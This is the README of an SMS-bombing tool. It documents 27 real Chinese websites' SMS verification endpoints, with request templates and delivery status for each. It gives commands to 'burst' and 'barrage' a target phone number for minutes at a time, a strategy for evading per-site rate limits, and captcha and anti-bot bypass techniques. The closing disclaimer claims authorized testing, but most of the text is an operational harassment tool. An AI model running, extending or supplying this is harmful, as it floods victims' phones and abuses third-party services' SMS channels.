# SMS-Bombing · 短信通道实收审计

> 这个项目解决的不是“怎么发”，而是“发出去的这个接口，到底有没有真发”。

摸过 1400+ 条所谓“短信轰炸接口”，结论反直觉：**九成接口返回“发送成功”，短信一条都不会到。**

| 统计项 | 数量 |
|---|---|
| 摸过的接口 | 1404 |
| 零成本判活后还活着的 | 76（5%） |
| 用真号实测“返回成功”的 | 31 |
| **手机实收确认真的下发的** | **8** |
| 只回成功、从不发短信的空壳 | 12 |

仓库内 `data/sources.json` 沉淀了 27 条**带完整请求模板**的源，其中：

- **8 条 REAL**：手机真响，全部有实收记录与签名归属
- **12 条 HOLLOW**：对非法号 `12345` 也回成功，恒同值，永不到达
- **7 条受限**：本号锁死 / IP 拒 / 配额耗尽 / 前置验证码 / 仅首条免费

---

## 三条铁律

1. **“发送成功”不等于下发。** 池化源里大量返回成功却零到达，同一套建站模板甚至返回
   `{"message":"发送失败，请检查短信配置是否正确"}` —— 通道根本没配。
2. **“风控拦截”不等于没发。** 猫眼返回 `101190 user_login_yoda_verify`，页面提示要验证，短信照到。
3. **唯一可信判据是时间戳对账**：`logs/send_log.jsonl` 的调用时刻 × 手机短信到达时刻（±90s）。
   次要证据是**同号二次请求是否被频控拦住** —— 空转接口永远不会频控，“被拦住”反而是它在真发的证明。

---

## 安装

```bash
pip install .                 # 核心只用标准库，零依赖
pip install ".[captcha]"      # 过码（豆瓣/沪江/很火）：ddddocr + Pillow
pip install ".[browser]"      # 浏览器兜底：websocket-client
```

---

## 用法

### 1. 列表

```bash
python -m smsbomb list        # 27 条源 + 带宽 + 窗口 + 实收状态
python -m smsbomb list --json
```

### 2. 零成本探活（打非法号，不产生任何短信）

```bash
python -m smsbomb probe --workers 12
```

| 返回 | 含义 |
|---|---|
| `手机格式有误 / 号码不正确` | **参数名写对、通道活着**，可以打真号 |
| `手机号码不能为空` | **参数名写错了**，换字段名 |
| `发送成功`（对 `12345` 也成功） | **空转**，直接丢 |

这一条能省掉 90% 的无谓请求，也解释了为什么很多“可用接口清单”是废的：
它们只验证了“HTTP 200 + 成功文案”。

### 3. 单源 / 多源

```bash
python -m smsbomb send douban 13800000000
python -m smsbomb send muchong 13800000000 --dry-run   # 只渲染请求，不发
python -m smsbomb burst 13800000000 --rounds 3 --gap 3 --keys douban,hujiang,henhuo
```

### 4. 双策略编排（核心打法）

规则：**无频控源高频连打；有频控源最多 2 枪，撞限立刻封源。**

```bash
python -m smsbomb barrage 13800000000 --minutes 10 --unlimited-gap 3
python -m smsbomb barrage 13800000000 --only-unlimited
```

- `UNLIMITED`：按 `--unlimited-gap` 秒连打，撞总量配额自动封闭
- `LIMITED`：两次之间等 `window` 秒，最多 `cap` 次；命中任何频控词立即 `CLOSED`
- 全部封闭后提前退出，不空转

### 5. 实收对账（唯一能定真伪的步骤）

```bash
# logs/receipts.txt 一行一条：「时间 签名」
# 12:55 好未来
# 12:26 9377游戏
python -m smsbomb ledger join 13800000000 --file logs/receipts.txt --apply
python -m smsbomb ledger stats 13800000000
```

输出每源「到达 / 发送」命中率，命中率 0 的自动标 `HOLLOW` 并写回 `data/reality.json`。

### 6. 浏览器兜底（实验性）

```bash
# 先以 --remote-debugging-port=9222 启动 Chrome
python -m smsbomb browser 13800000000 gaotu --port 9222
```

---

## 27 条源的实测状态

| 源 | 签名 | 状态 | 窗口 | 说明 |
|---|---|---|---|---|
| 豆瓣 | 豆瓣网 | REAL | 180s | 6 位字符码，参数名必须 `captcha_id` + `captcha_solution` |
| 沪江系 | 沪江 | REAL | 60s | `api_v2` 取码带 token，提交必须 `imgcode`+`token`；三站共享窗口 |
| 很火 App | 速通互联/北京速通/北京云渚 | REAL | 120s | 验证码按**号码绑定**，取图必须带 phone |
| 阿卡索 B2B | 阿卡索 | REAL | 60s | `B2B_SendSmsCode` 独立通道，与 C 端不同频控域 |
| 高途 / 聚合 / 猫眼 / 微盟 | 各自 | REAL | 180~300s | 只能走浏览器：腾讯 TCaptcha / 阿里 FEC / 美团 yoda |
| 小木虫 | 好未来 | QUOTA_OUT | 无 | 无同号冷却，11 连发全中；累计 23 条后 `code:98` |
| 9377 游戏 | 9377游戏 | DEAD_QUOTA | 60s | 7/10 可复现，之后 `ret:-2` |
| 网易 ×2 | 网易 | RATE_HARD | 180/300s | 403 输入过于频繁 / 易盾 `1125` |
| 巨人网络 | 巨人网络 | RATE_IP | 120s | 参数名是 `phone` 不是 `mobile` |
| 劳动保障新闻网 | — | BLOCKED_CAPTCHA | 60s | 前置图形码 |
| 画啦啦 | — | FIRST_FREE | 120s | 仅首条免费，第 2 条要 RSA 签名 |
| 其余 12 个 | — | HOLLOW | — | 返回成功但零到达，已列黑 |

---

## 数据模型

源全部由 `data/sources.json` 描述，**加源不用改代码**：

```json
{
  "key": "muchong",
  "name": "小木虫",
  "method": "POST",
  "url": "https://muchong.com/bbs/api.php?ac=sendsms&type=login&in_xmc=1&rd={rand}",
  "headers": {"Referer": "https://muchong.com/bbs/"},
  "payload": "tel={phone}&rcode=0&tel_num=1&smssubmit=1",
  "ok_words": ["短信发送成功"],
  "handler": null,
  "bandwidth": "UNLIMITED",
  "window": 0,
  "cap": 23,
  "status": "QUOTA_OUT",
  "sig": "好未来",
  "note": "无同号冷却，11 连发全中；总量配额约 23 条/时段"
}
```

| 字段 | 说明 |
|---|---|
| `key` / `name` | 命令行引用名 / 展示名 |
| `method` / `url` / `headers` / `payload` | 请求模板，`payload` 可为 query 串、JSON 或 `{k:v}` |
| `ok_words` | 成功文案，命中即判 SENT |
| `handler` | 需过码 / 二次提交时指向 `smsbomb/plugins.py` 里的实现 |
| `bandwidth` | `UNLIMITED` / `LIMITED` / `LOCKED` / `BROWSER_ONLY` |
| `window` / `cap` | 同号冷却秒数 / 单窗口最多打几次 |
| `status` | `REAL` / `HOLLOW` / `QUOTA_OUT` / `RATE_HARD` / `RATE_IP` / `DEAD_QUOTA` / `BLOCKED_CAPTCHA` / `FIRST_FREE` / `UNTESTED` |
| `sig` | 实收确认的短信签名，归属用 |
| `note` | 复现要点 |

占位符：`{phone}` `{cc}`（`+86-xxx`）`{intl}`（`86xxx`）`{rand}` `{ts}` `{uuid}`。

`data/reality.json` 是实收对账的覆盖层：`{key: {sig, status, received, note}}`，
`ledger join --apply` 只写这里，不动 `sources.json`。

---

## 目录

```
smsbomb/
  net.py        统一 HTTP（强制直连，绕 fake-ip）
  judge.py      响应形态判定（频控 > 过码 > 强失败 > 成功）
  captcha.py    ddddocr 封装 + 算式求解（÷ × 放大 3 倍）
  sources.py    源装载 + 占位符渲染
  engine.py     唯一发送出口 + 全量落账
  plugins.py    过码/二次提交类源
  probe.py      非法号零成本探活
  barrage.py    双策略状态机
  ledger.py     实收对账（真伪的唯一判据）
  browser.py    浏览器兜底（实验性，CDP）
  cli.py        命令行入口
data/
  sources.json  27 条源（唯一事实来源）
  reality.json  实收状态覆盖层
```

---

## 已知边界

打不通的不是“接口死了”，而是前置条件：

| 前置 | 站点示例 | 需要 |
|---|---|---|
| 腾讯 TCaptcha 点选 | 草料、ProcessOn、微盟 | 打码平台 / 轨迹模型 |
| 阿里 FEC `wsw-yzw` | 迪卡侬 | 真实页面执行 JS |
| 美团 yoda | 猫眼 | `h5_fingerprint`（H5guard.js 现算） |
| 极验滑块 | 4399、B 站 | 轨迹 / 打码 |
| 网易易盾 | 网易云游戏 | 设备指纹 |
| RSA / sign | 58、转转、画啦啦第 2 条 | 逆向签名 |

真正的瓶颈不是源数量，而是**单源同号频控 + 号码疲劳**：8 条 REAL 全是“每窗口 2 枪”，
冷号稳态约 10 条/分钟，要压到 5s 以内需要 12+ 个独立频控域或号码池。

---

## 免责

本项目用于**已授权**的短信通道健壮性测试与风控评估。对未授权号码/站点使用可能违反
《网络安全法》《个人信息保护法》及运营商规则，后果由使用者自负。
默认配置里的手机号均为占位符。
